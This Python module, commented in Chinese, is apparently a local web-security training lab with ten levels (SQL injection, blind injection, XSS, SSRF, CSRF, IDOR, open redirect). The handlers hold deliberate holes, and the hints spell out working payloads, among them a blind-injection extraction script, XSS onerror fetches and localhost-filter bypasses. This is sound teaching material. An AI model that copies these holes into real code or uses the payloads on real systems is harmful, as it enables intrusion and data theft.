"""websec-lab 的十道关卡：页面 + 服务端真实判定。"""
import re
import urllib.request
from urllib.parse import urljoin, urlsplit

import core

A_GROUP = ["sqli-login", "union", "blind", "xss-reflect", "ssrf", "csrf"]
B_GROUP = ["idor", "redirect", "xss-filter", "token"]
ORDER = A_GROUP + B_GROUP
HTML = "text/html; charset=utf-8"
TEXT = "text/plain; charset=utf-8"


def qv(q, k, d=""):
    """取查询参数（兼容 list / str 两种来源）。"""
    v = q.get(k, d)
    if isinstance(v, list):
        v = v[0] if v else d
    return v if isinstance(v, str) else str(v)

LEVELS = {
"sqli-login": dict(
  title="第 1 关 · SQL 注入：不输密码直接登录",
  what="登录框把输入拼进 SQL 语句，WHERE 的条件能不能被改掉。",
  goal="让服务器认为你已经是 admin（不需要知道密码）。",
  h1="看登录框背后的 SQL：username='你输入的' AND password='你输入的'。你能不能在中间插话？",
  h2="用户名填 <code>' OR 1=1-- </code>（OR 后留空格，-- 后也留一个空格），密码随便填。\n"
     "注意：必须是英文单引号 ' 和两个英文减号 --；手机输入法常把 -- 变成 —、把 ' 变成 ’，那就不算注入了。",
  principle="SQL 里单引号是「数据」的边界；你在边界外面加一个 OR，WHERE 就永远为真，服务器只好认你。"),
"union": dict(
  title="第 2 关 · UNION 拖库",
  what="一个只会按 id 查资料的页面，能不能把别的表也读出来。",
  goal="把 secrets 表里那条 flag 读出来，并提交到这里。",
  h1="UNION 就是「把两条 SELECT 的结果上下摞成一张表」：原来只查 profiles（资料表），"
     "你在后面再接一句查 secrets（藏 flag 的表），flag 就跟着出现在同一张表里。两句的列数要一样（都是 3 列）。",
  h2="在 ?id= 后面接 <code>0 UNION SELECT id, name, flag FROM secrets</code>，flag 会出现在表格里。",
  principle="UNION 是把你自己的 SELECT 摞在别人的 SELECT 后面，列数对上，多出来的行就一起显示了。"),
"blind": dict(
  title="第 3 关 · 时间盲注：页面不说话，用快慢问问题",
  what="页面永远只回「查询完成」，看不到结果，也看不到报错。",
  goal="用「条件真就慢、条件假就快」把 blind_secret 表里的 3 位密钥一位一位试出来，提交它。",
  h1="只有 id 参数可控。我给 SQLite 装了一个 sleep(秒) 函数，SQL 里可以写 <code>1 AND (CASE WHEN 条件 THEN sleep(0.5) ELSE 0 END)</code>。",
  h2="终端跑这段循环（逐位试）：\n"
     "python3 - <<'PY'\nimport urllib.request, urllib.parse, time\n"
     "base='http://127.0.0.1:65415/l/blind?id=1'\nsec=''\n"
     "for i in (1,2,3):\n    for c in '0123456789abcdef':\n"
     "        p=f\" AND (CASE WHEN (SELECT substr(secret,{i},1) FROM blind_secret)='{c}' THEN sleep(0.5) ELSE 0 END)\"\n"
     "        t=time.time(); urllib.request.urlopen(base+urllib.parse.quote(p),timeout=10).read()\n"
     "        if time.time()-t>0.35: sec+=c; print(i,c,round(time.time()-t,2)); break\n"
     "print('secret=',sec)\nPY",
  principle="看不见结果也能问问题：条件真服务器就慢，条件假就快，一位一位试到底。"),
"xss-reflect": dict(
  title="第 4 关 · 反射型 XSS",
  what="你输入的内容被原样塞进 HTML 里，浏览器会把它当代码执行。",
  goal="让这个页面真的执行一段 JS，并让它回头请求服务器上的回调地址（带对 token 才算）。",
  h1="先输入 <code>&lt;b&gt;粗体&lt;/b&gt;</code>，看它是被当文字还是当标签。",
  h2="把 q 换成 <code>&lt;img src=x onerror=\"fetch('/l/beacon?l=xss-reflect&amp;t=页面上的token')\"&gt;</code>。",
  principle="浏览器看到 HTML 就执行，它分不清哪段是网站写的、哪段是你塞进去的。"),
"ssrf": dict(
  title="第 5 关 · SSRF：借服务器的网络出口进内网",
  what="服务器会替你去访问任意网址，包括只有它自己能进的内网。",
  goal="读出 127.0.0.1:65416 内网服务的密钥，提交到这里。",
  h1="过滤把 localhost 和 127.0.0.1 这两个**字**挡了，但连接用的是**地址**。你之前用过马甲。",
  h2="试 <code>http://127.1:65416/secret</code>、<code>http://2130706433:65416/secret</code> 或 <code>http://127.0.0.2:65416/secret</code>。浏览器直接开 65416 会 403。",
  principle="SSRF 借的是服务器的网络出口，不是密码——内网服务只信任「自己人」。"),
"csrf": dict(
  title="第 6 关 · CSRF：让别人浏览器替你改数据",
  what="改状态的接口只看 Cookie。受害者点开你写的页面，就会被悄悄改掉昵称。",
  goal="让机器人（受害者）的昵称变成 attacker-was-here。",
  h1="改状态的接口是 <code>/l/csrf/set?name=...</code>，只认受害者的 Cookie。你自己打开它没用——你的 Cookie 不是受害者的。",
  h2="陷阱页写：<code>&lt;img src=\"/l/csrf/set?name=attacker-was-here\" width=1 height=1&gt;</code>，保存后点「让机器人访问」。",
  principle="CSRF 骗的是「这个动作是谁发起的」，不是权限——受害者的浏览器带着自己的 Cookie 乖乖照做。"),
"idor": dict(
  title="第 7 关 · IDOR 越权：改 URL 里的数字",
  what="服务器只检查你登录了没有，不检查这条数据是不是你的。",
  goal="用自己这个身份，读出 user_id=1 的私密内容并提交。",
  h1="你现在是「游客7号」，收件箱地址是 <code>?user_id=7</code>。数字只是 URL 里的一个参数。",
  h2="改成 <code>/l/idor?user_id=1</code>，把看到的私密字条整段复制到下面的提交框。",
  principle="服务器只检查「你登录了吗」，没检查「这条数据是不是你的」。"),
"redirect": dict(
  title="第 8 关 · 开放重定向",
  what="登录成功后按 ?next= 跳转，代码只检查 next 是不是以 / 开头。",
  goal="让服务器返回 302，跳到站外（Location 的主机不是 127.0.0.1:65415）。",
  h1="浏览器把 <code>//example.com</code> 也当成地址，可它以 / 开头，能过检查。",
  h2="访问 <code>/l/redirect?next=//example.com</code>，看 302 的 Location 指向哪里。",
  principle="开放重定向本身不改数据，但能让「可信的登录页」变成钓鱼跳板——链接上还挂着你信任的域名。"),
"xss-filter": dict(
  title="第 9 关 · XSS 过滤绕过",
  what="页面过滤了 &lt;script 和 alert(，还有别的路能执行 JS 吗？",
  goal="同样让页面执行 JS 并回调服务器（token 在页面上）。",
  h1="能执行 JS 的不止 &lt;script&gt;：图片加载失败会触发 onerror，HTML 有几十个事件属性。",
  h2="<code>&lt;img src=x onerror=\"fetch('/l/beacon?l=xss-filter&amp;t=页面上的token')\"&gt;</code>（过滤只删 script 和 alert，这个能过）。",
  principle="黑名单只认得它见过的写法；能执行 JS 的入口远不止 &lt;script&gt; 一个。"),
"token": dict(
  title="第 10 关 · 带 CSRF Token 的关",
  what="表单里有服务器下发的 token，防御的就是伪造请求。要先把它读出来，再自己拼一个完整请求。",
  goal="用你这条会话的 token，把金库的值改成 vault-open。",
  h1="token 藏在表单的隐藏字段里。提交按钮被禁用了，所以你只能自己去终端发 POST。",
  h2="1) 打开 <code>/l/token?src=1</code>，抄下表单里的 token；2) 把下面这段贴进终端，填好 sid 和 token：\n"
     "python3 - <<'PY'\nimport urllib.request, urllib.parse\n"
     "sid='页面上的sid'; tok='源码里的token'\n"
     "d=urllib.parse.urlencode({'token':tok,'value':'vault-open'}).encode()\n"
     "r=urllib.request.Request('http://127.0.0.1:65415/l/token/save', data=d, headers={'Cookie':'sid='+sid})\n"
     "print('提交完成')\nPY\n"
     "（如果你装了 curl，也可以用：curl -s -b 'sid=你的sid' -d 'token=你的token&amp;value=vault-open' "
     "http://127.0.0.1:65415/l/token/save）",
  principle="Token 是服务器发给这条会话的随机凭证；没有它，伪造的请求在服务端过不了关。"),
}


# ---------------- 页面外壳 ----------------
def page(lid, inner):
    L = LEVELS[lid]
    st = core.pstate(lid)
    if st.get("passed_at"):
        status = "✅ 已通过（%s）" % core.ago(st["passed_at"])
    elif st.get("attempts"):
        status = "🟡 进行中 · 来过 %d 次 · 卡了 %s" % (st["attempts"], core.stuck(st.get("first_seen")))
    else:
        status = "⬜ 未开始"
    top = ("<a href='/'>← 关卡列表</a>"
           "<div class='card h'><h1>%s</h1>"
           "<div class='k'><b>这一关考什么：</b>%s</div>"
           "<div class='k'><b>成功条件：</b>%s</div>"
           "<div class='k'><b>你卡住时：</b>页面底部的提示，第一次点给方向，第二次点给做法</div>"
           "<div class='k tk'>状态：%s</div></div>") % (L["title"], L["what"], L["goal"], status)
    done = ""
    if st.get("passed_at"):
        done = "<div class='card ok'><b>原理一句话：</b>%s</div>" % L["principle"]
    hints = ("<details><summary>提示 1 · 方向（点开）</summary><p>%s</p>"
             "<details><summary>提示 2 · 做法（再点一次）</summary>"
             "<div class='p'>%s</div></details></details>") % (L["h1"], L["h2"])
    body = top + inner + done + hints + "<p class='tk'><a href='/'>返回首页</a></p>"
    return 200, HTML, core.shell(L["title"], body), {}


def reply(msg, ok, lid):
    inner = "<div class='card %s'>%s</div>" % ("ok" if ok else "bad", msg)
    return page(lid, inner)


def txt(s, code=200):
    return code, TEXT, s, {}


SMART = {"’": "'", "‘": "'", "‛": "'", "“": '"', "”": '"',
         "—": "--", "–": "--", "―": "--", "−": "-", "－": "-", "　": " "}


def normalize(s):
    """把全角字符、弯引号、长破折号换回英文，免得手机输入法坑人。"""
    out = "".join(chr(ord(ch) - 0xFEE0) if 0xFF01 <= ord(ch) <= 0xFF5E else SMART.get(ch, ch)
                  for ch in s)
    return out, out != s


# ---------------- 第 1 关：SQL 登录 ----------------
def sql_login(method, q, body, sess):
    lid = "sqli-login"
    msg = ""
    sql_shown = ""
    if method == "POST":
        raw_u, raw_p = body.get("u", ""), body.get("p", "")
        u, fix_u = normalize(raw_u)
        p, fix_p = normalize(raw_p)
        if fix_u or fix_p:
            msg += ("<div class='card bad'>注意：你输入里混了全角字符或弯引号/长破折号，"
                    "服务器先把它换回英文再拼 SQL（手机输入法常干这事）：<code>%s</code> → <code>%s</code></div>"
                    % (core.esc(raw_u), core.esc(u)))
        sql = "SELECT username FROM users WHERE username='%s' AND password='%s'" % (u, p)
        sql_shown = "<div class='card tk'>服务器实际执行的 SQL：<div class='p'>%s</div></div>" % core.esc(sql)
        try:
            row = core.db().execute(sql).fetchone()
        except Exception as e:
            core.record_fail(lid)
            return reply("SQL 报错：%s<br><span class='tk'>报错本身也是线索。</span>%s"
                         % (core.esc(e), sql_shown), False, lid)
        if row:
            sess["user"] = row["username"]
            if row["username"] == "admin":
                core.mark_pass(lid)
            msg = "<div class='card ok'>登录成功！服务器当前认为你是：<b>%s</b></div>" % core.esc(row["username"])
        else:
            core.record_fail(lid)
            if "'" not in raw_u:
                tip = ("<div class='tk'>看出问题了吗？你输入的用户名里<b>一个单引号都没有</b>。"
                       "SQL 会把引号里的内容当<b>文字</b>，不会当命令——第一步得先补一个 "
                       "<code>'</code> 把原来那个字符串提前结束。</div>")
            else:
                tip = ("<div class='tk'>对照上面那行 SQL：如果整段输入都被夹在一对引号中间，"
                       "它就只是普通文字。你需要先用一个单引号把原来的字符串提前关掉。</div>")
            msg = "<div class='card bad'>登录失败：没有这个用户，或密码不对。</div>" + tip
    u_val = body.get("u", "") if method == "POST" else ""
    p_val = body.get("p", "") if method == "POST" else ""
    form = ("<form method='post' class='card'><label class='k'>用户名</label>"
            "<input name='u' value='%s'>"
            "<label class='k'>密码</label><input name='p' type='password' value='%s'>"
            "<p><button>登录</button></p></form>"
            "<p class='tk'>你填的内容会原样拼进上面那句 SQL（空格和引号都算）；当前身份：%s</p>") % (
        core.esc(u_val), core.esc(p_val), core.esc(sess.get("user") or "未登录"))
    return page(lid, msg + sql_shown + form)


# ---------------- 第 2 关：UNION ----------------
def _union_view(i, secret="", msg=""):
    sql = "SELECT id, name, bio FROM profiles WHERE id=" + i
    try:
        rows = core.db().execute(sql).fetchall()
        cells = "".join("<tr><td>%s</td><td>%s</td><td>%s</td></tr>" %
                        tuple(core.esc(r[k]) for k in ("id", "name", "bio")) for r in rows)
        out = "<table><tr><th>id</th><th>name</th><th>bio</th></tr>%s</table>" % (
            cells or "<tr><td colspan=3>没有结果</td></tr>")
        out = ("<div class='card'><div class='tk'>执行的 SQL：SELECT id, name, bio FROM profiles WHERE id=%s</div>%s</div>"
               % (core.esc(i), out))
    except Exception as e:
        out = "<div class='card bad'>SQL 报错：%s</div>" % core.esc(e)
    form = ("<form class='card' method='get'><label class='k'>查资料的 id（这里就是注入点）</label>"
            "<input name='id' value='%s'><p><button>查询</button></p></form>"
            "<form class='card' method='post'><label class='k'>提交你读到的 flag</label>"
            "<input name='secret' value='%s'><p><button>提交</button></p></form>") % (
        core.esc(i), core.esc(secret))
    return page("union", msg + out + form)


def union(method, q, body, sess):
    i = qv(q, "id", "1")
    if method != "POST":
        return _union_view(i)
    got = (body.get("secret") or "").strip()
    real = core.db().execute("SELECT flag FROM secrets WHERE id=1").fetchone()[0]
    if got and got == real:
        core.mark_pass("union")
        return _union_view(i, got, "<div class='card ok'>对了！flag 提交正确。</div>")
    core.record_fail("union")
    return _union_view(i, got, "<div class='card bad'>不对。库里的 flag 是一整段文字，"
                     "要一字不差——开头的 <code>flag{</code> 和结尾的 <code>}</code> 也算，别多空格。</div>")


# ---------------- 第 3 关：时间盲注 ----------------
def _blind_view(i, secret="", msg=""):
    try:
        core.db().execute("SELECT count(*) FROM profiles WHERE id=" + i).fetchone()
    except Exception:
        pass
    form = ("<form class='card' method='get'><label class='k'>id（注入点）</label>"
            "<input name='id' value='%s'><p><button>查询</button></p></form>"
            "<form class='card' method='post'><label class='k'>提交你挖到的 3 位密钥</label>"
            "<input name='secret' value='%s'><p><button>提交</button></p></form>") % (
        core.esc(i), core.esc(secret))
    inner = "<div class='card'><b>查询完成。</b>服务器没告诉你查到没有，也没有报错。</div>"
    return page("blind", msg + inner + form)


def blind(method, q, body, sess):
    i = qv(q, "id", "1")
    if method != "POST":
        return _blind_view(i)
    got = (body.get("secret") or "").strip()
    real = core.db().execute("SELECT secret FROM blind_secret WHERE id=1").fetchone()[0]
    if got and got == real:
        core.mark_pass("blind")
        return _blind_view(i, got, "<div class='card ok'>对了！盲注挖出来的密钥就是它。</div>")
    core.record_fail("blind")
    return _blind_view(i, got, "<div class='card bad'>不对。是 3 位十六进制字符（0-9 a-f）。</div>")


# ---------------- 第 4/9 关：XSS ----------------
def xss(lid):
    def handler(method, q, body, sess):
        tok = core.xtok(sess, lid)
        raw = qv(q, "q")
        shown = ""
        if raw:
            if lid == "xss-reflect":
                shown = "<div class='card'>你输入的是：%s</div>" % raw            # 故意不过滤
            else:
                cleaned = re.sub(r"<script", "", raw, flags=re.I)
                cleaned = re.sub(r"alert\(", "", cleaned, flags=re.I)
                shown = ("<div class='card'>过滤后的内容：%s</div>"
                         "<div class='tk'>过滤规则：删掉 &lt;script 和 alert(</div>") % cleaned
        form = ("<form class='card' method='get'><label class='k'>输入点</label>"
                "<input name='q' value='%s'><p><button>回显</button></p></form>") % core.esc(raw)
        tk = ("<div class='card tk'>本关回调 token：<code>%s</code><br>"
              "JS 执行后去请求 <code>/l/beacon?l=%s&amp;t=%s</code></div>") % (tok, lid, tok)
        return page(lid, shown + form + tk)
    return handler


def beacon(q, sess):
    lid = qv(q, "l")
    t = qv(q, "t")
    if lid not in ("xss-reflect", "xss-filter"):
        return txt("unknown level", 404)
    if sess["xtok"].get(lid) == t:
        core.mark_pass(lid)
        return txt("ok 已记录：%s 的 JS 真的执行了" % lid)
    return txt("token 不对", 403)


# ---------------- 第 5 关：SSRF ----------------
def _ssrf_view(u="", key="", msg="", fetched=""):
    if u:
        low = u.lower()
        if "localhost" in low or "127.0.0.1" in low:
            fetched = "<div class='card bad'>被拦截：URL 里出现了 localhost / 127.0.0.1。</div>"
        elif not low.startswith("http://"):
            fetched = "<div class='card bad'>只接受 http:// 开头的地址。</div>"
        else:
            try:
                req = urllib.request.Request(u, headers={"X-From-App": core.APP_TOKEN})
                with urllib.request.urlopen(req, timeout=6) as r:
                    text = r.read(4000).decode("utf-8", "replace")
                fetched = ("<div class='card'>服务器访问 %s 的结果（状态 %s）：<div class='p'>%s</div></div>"
                           % (core.esc(u), r.status, core.esc(text)))
            except Exception as e:
                fetched = "<div class='card bad'>访问失败：%s</div>" % core.esc(e)
    form = ("<form class='card' method='get'><label class='k'>让服务器去访问这个网址</label>"
            "<input name='url' value='%s' placeholder='http://...'>"
            "<p><button>访问</button></p></form>"
            "<form class='card' method='post'><label class='k'>提交内网密钥</label>"
            "<input name='key' value='%s'><p><button>提交</button></p></form>") % (
        core.esc(u), core.esc(key))
    return page("ssrf", msg + fetched + form)


def ssrf(method, q, body, sess):
    if method != "POST":
        return _ssrf_view(qv(q, "url"))
    got = (body.get("key") or "").strip()
    if got and got == core.state_get("internal_key"):
        core.mark_pass("ssrf")
        return _ssrf_view("", got, "<div class='card ok'>对了！内网密钥提交正确。</div>")
    core.record_fail("ssrf")
    return _ssrf_view("", got, "<div class='card bad'>不对。再让服务器去内网服务看一眼。</div>")


# ---------------- 第 6 关：CSRF ----------------
def _bot_visit(url, sid):
    cookie = "sid=" + sid
    req = urllib.request.Request(url, headers={"Cookie": cookie})
    with urllib.request.urlopen(req, timeout=6) as r:
        html = r.read(8000).decode("utf-8", "replace")
    for src in re.findall(r"<img[^>]+src=[\"']([^\"']+)", html, re.I)[:5]:
        u = urljoin(url, src)
        if not u.startswith("http://%s:%d/" % (core.HOST, core.PORT)):
            continue
        try:
            urllib.request.urlopen(urllib.request.Request(u, headers={"Cookie": cookie}),
                                   timeout=6).read()
        except Exception:
            pass


def csrf(method, q, body, sess):
    lid = "csrf"
    # 进度被清空后，把受害者状态也复位，避免「一打开就自动通过」
    if core.state_get("victim_nick") == "attacker-was-here" and not core.is_passed(lid):
        core.state_set("victim_nick", "小明")
    msg = ""
    act = body.get("act", "")
    if method == "POST" and act == "save":
        sess["bait"] = body.get("html", "")
        msg = ("<div class='card ok'>已保存。你的陷阱页：<code>/l/csrf/mine?sid=%s</code></div>"
               % sess["sid"])
    if method == "POST" and act == "visit":
        vurl = "http://%s:%d/l/csrf/mine?sid=%s" % (core.HOST, core.PORT, sess["sid"])
        try:
            _bot_visit(vurl, core.state_get("victim_sid"))
            msg = ("<div class='card'>机器人访问完你的陷阱页了。受害者昵称现在：<b>%s</b></div>"
                   % core.esc(core.state_get("victim_nick")))
        except Exception as e:
            msg = "<div class='card bad'>机器人没访问成功：%s</div>" % core.esc(e)
        if core.state_get("victim_nick") == "attacker-was-here":
            core.mark_pass(lid)
            return reply("<b>成功！</b>受害者的昵称已经被你改掉了。", True, lid)
        core.record_fail(lid)
    mine = ("<div class='card'>受害者当前昵称：<b>%s</b>（目标：改成 attacker-was-here）</div>"
            "<div class='tk'>你是攻击者，不用登录。你打开陷阱页只会带你自己的 Cookie，受害者不会变——这正是 CSRF 的关键。</div>"
            % core.esc(core.state_get("victim_nick")))
    editor = ("<form class='card' method='post'><label class='k'>写你的陷阱页 HTML（机器人会打开它，并跟着里面的 &lt;img&gt; 去访问）</label>"
              "<textarea name='html' rows='4'>%s</textarea>"
              "<input type='hidden' name='act' value='save'>"
              "<p><button>保存陷阱页</button></p></form>") % core.esc(sess.get("bait", ""))
    if sess.get("bait"):
        editor += ("<div class='card'><a href='/l/csrf/mine?sid=%s' target='_blank'>预览我的陷阱页</a>"
                   "<form method='post' style='margin-top:8px'>"
                   "<input type='hidden' name='act' value='visit'>"
                   "<button>让机器人访问我的陷阱页</button></form></div>") % sess["sid"]
    return page(lid, msg + mine + editor)


def csrf_mine(q, sess):
    other = core.SESSIONS.get(qv(q, "sid"))
    html = other.get("bait", "") if other else ""
    return 200, HTML, html or "<p>陷阱页是空的</p>", {}


def csrf_setter(q, sess):
    if sess["sid"] != core.state_get("victim_sid"):
        return txt("403 只有受害者本人能改", 403)
    core.state_set("victim_nick", qv(q, "name")[:60])
    return txt("ok")


# ---------------- 第 7 关：IDOR ----------------
def _idor_view(sess, uid_i, secret="", msg=""):
    row = core.db().execute("SELECT private FROM inbox WHERE id=?", (uid_i,)).fetchone()
    info = ("<div class='card'>你当前登录的身份：<b>%s</b>（user_id=%d）</div>"
            "<div class='card'>user_id=%s 的收件箱：<div class='p'>%s</div></div>") % (
        core.esc(sess["name"]), sess["uid"], core.esc(uid_i),
        core.esc(row["private"]) if row else "没有这个用户")
    form = ("<form class='card' method='get'><label class='k'>换个 user_id 看看</label>"
            "<input name='user_id' value='%s'><p><button>打开</button></p></form>"
            "<form class='card' method='post'><label class='k'>提交 user_id=1 的私密内容</label>"
            "<input name='secret' value='%s'><p><button>提交</button></p></form>") % (
        core.esc(uid_i), core.esc(secret))
    return page("idor", msg + info + form)


def idor(method, q, body, sess):
    uid = qv(q, "user_id", str(sess["uid"]))
    try:
        uid_i = int(uid)
    except ValueError:
        uid_i = sess["uid"]
    if method != "POST":
        return _idor_view(sess, uid_i)
    got = (body.get("secret") or "").strip()
    if sess["uid"] == 1:
        return _idor_view(sess, uid_i, got, "<div class='card bad'>你就是 user_id=1 本人，这不算越权。</div>")
    real = core.db().execute("SELECT private FROM inbox WHERE id=1").fetchone()[0]
    m = re.search(r"flag\{[^}]+\}", real)
    if got and (got == real or (m and m.group(0) in got)):
        core.mark_pass("idor")
        return _idor_view(sess, uid_i, got, "<div class='card ok'>对了！你读到了别人的私密内容。</div>")
    core.record_fail("idor")
    return _idor_view(sess, uid_i, got, "<div class='card bad'>不对，把 user_id=1 的内容完整复制过来。</div>")


# ---------------- 第 8 关：开放重定向 ----------------
def redirect(method, q, body, sess):
    lid = "redirect"
    nxt = qv(q, "next")
    if nxt:
        if not nxt.startswith("/"):
            return reply("拦截：next 必须以 / 开头（当前是 %s）" % core.esc(nxt), False, lid)
        target = urljoin("http://%s:%d/l/redirect" % (core.HOST, core.PORT), nxt)
        host = urlsplit(target).netloc
        if host and host != "%s:%d" % (core.HOST, core.PORT):
            core.mark_pass(lid)
            return 302, HTML, "<p>302 → %s</p>" % core.esc(nxt), {"Location": nxt}
        info = "<div class='card'>登录成功，按 next 跳转。</div>"
    else:
        info = ""
    form = ("<form class='card' method='get'><label class='k'>登录成功后跳转到（next）</label>"
            "<input name='next' value='%s'><p><button>登录并跳转</button></p></form>"
            % core.esc(nxt or "/"))
    return page(lid, info + form)


# ---------------- 第 10 关：CSRF Token ----------------
def token_level(method, q, body, sess):
    lid = "token"
    msg = ""
    if method == "POST":
        t, v = body.get("token", ""), body.get("value", "")
        if t != sess["csrf_token"]:
            core.record_fail(lid)
            msg = "<div class='card bad'>token 不对，服务器拒绝了。</div>"
        elif v != "vault-open":
            msg = "<div class='card bad'>token 对了，但 value 要改成 vault-open。</div>"
        else:
            core.state_set("vault", v)
            core.mark_pass(lid)
            msg = "<div class='card ok'>通过：token 正确，金库已被改成 vault-open。</div>"
    if qv(q, "src") == "1":
        return txt("<form method='post' action='/l/token/save'>\n"
                   "  <input type='hidden' name='token' value='%s'>\n"
                   "  <input type='hidden' name='value' value='locked'>\n"
                   "  <button disabled>提交</button>\n</form>" % sess["csrf_token"])
    vault = core.state_get("vault")
    if vault == "vault-open" and not core.is_passed(lid):
        core.state_set("vault", "locked")
        vault = "locked"
    src_form = ("<form method='post' action='/l/token/save'>"
                "<input type='hidden' name='token' value='%s'>"
                "<input type='hidden' name='value' value='locked'>"
                "<button disabled>提交</button></form>") % sess["csrf_token"]
    info = ("<div class='card'><b>金库当前值：</b>%s</div>"
            "<div class='card'>页面上的正常表单（按钮被禁用，你只能自己构造请求）："
            "<div class='p'>%s</div></div>"
            "<div class='card tk'>你的会话 Cookie：<code>sid=%s</code><br>"
            "token 在哪：<a href='/l/token?src=1'>看这个表单的源码</a></div>") % (
        core.esc(vault), core.esc(src_form), sess["sid"])
    return page(lid, msg + info)


# ---------------- 路由 ----------------
GET_LEVEL = {"/l/" + i: i for i in ORDER}
POST_LEVEL = {"/l/sqli-login": sql_login, "/l/union": union, "/l/blind": blind,
              "/l/ssrf": ssrf, "/l/csrf": csrf, "/l/idor": idor, "/l/token": token_level}


def handle(method, path, q, body, sess):
    """返回 (code, ctype, body, headers) 或 None（未匹配）。"""
    if method == "GET" and path in GET_LEVEL:
        lid = GET_LEVEL[path]
        core.record_visit(lid)
        fn = {"sqli-login": sql_login, "union": union, "blind": blind, "ssrf": ssrf,
              "csrf": csrf, "idor": idor, "redirect": redirect, "token": token_level,
              "xss-reflect": xss("xss-reflect"), "xss-filter": xss("xss-filter")}[lid]
        return fn("GET", q, body, sess)
    if method == "POST" and path in POST_LEVEL:
        return POST_LEVEL[path]("POST", q, body, sess)
    if path == "/l/beacon":
        return beacon(q, sess)
    if path == "/l/token/save":
        return token_level("POST", q, body, sess)
    if path == "/l/csrf/mine":
        return csrf_mine(q, sess)
    if path == "/l/csrf/set":
        return csrf_setter(q, sess)
    return None
